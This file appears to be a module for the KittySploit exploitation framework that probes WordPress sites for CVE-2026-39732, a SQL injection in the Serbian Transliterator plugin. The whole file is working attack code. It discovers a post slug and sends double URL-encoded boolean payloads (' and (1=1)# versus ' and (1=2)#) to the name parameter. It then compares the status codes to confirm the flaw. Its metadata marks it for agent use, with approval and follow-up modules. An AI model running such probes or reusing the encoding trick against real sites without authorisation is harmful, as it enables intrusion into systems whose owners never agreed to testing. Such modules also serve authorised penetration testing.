#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-39732 — Serbian Transliterator ?name= double-encoded SQLi."""

from __future__ import annotations

import re

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "Serbian Transliterator CVE-2026-39732 SQLi probe",
        "description": (
            "Boolean inference via 200 vs 404 on /?name= payloads."
        ),
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-39732"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-39732"],
        "tags": ["wordpress", "sqli", "cve-2026-39732", "auxiliary", "kev"],
        "agent": {
            "approval_required": True,
            "produces": ["vuln_proof"],
            "chain": {
                "suggested_followups": [
                    "scanner/http/wp_serbian_transliteration_cve_2026_39732_detect",
                ],
            },
        },
    }

    post_slug = OptString("", "Post slug (auto from REST API if empty)", required=False)

    def _slug(self) -> str:
        manual = str(self.post_slug or "").strip()
        if manual:
            return manual
        r = self.http_request(
            "GET",
            "/?rest_route=/wp/v2/posts&per_page=1&_fields=slug",
            allow_redirects=False,
        )
        if not r or int(r.status_code or 0) != 200:
            return "hello-world"
        m = re.search(r'"slug":"([a-z0-9]+(?:[-_][a-z0-9]+)*)"', r.text or "")
        return m.group(1) if m else "hello-world"

    def _payload(self, slug: str, suffix: str) -> str:
        enc_slug = slug.replace("-", "%252D").replace("_", "%255F")
        return f"/?name={enc_slug}{suffix}"

    def _probe(self, path: str) -> int:
        r = self.http_request("GET", path, allow_redirects=False)
        return int(r.status_code or 0) if r else 0

    def run(self):
        slug = self._slug()
        true_path = self._payload(slug, "%2527%2520and%2520%25281%253D1%2529%2523")
        false_path = self._payload(slug, "%2527%2520and%2520%25281%253D2%2529%2523")
        sc_true = self._probe(true_path)
        sc_false = self._probe(false_path)
        if sc_true in (200, 301) and sc_false == 404:
            print_success(f"Transliterator SQLi boolean mismatch for slug {slug!r}")
            self.set_info(severity="critical", cve="CVE-2026-39732", slug=slug)
            return True
        print_error(f"Unexpected status pair {sc_true}/{sc_false}")
        return False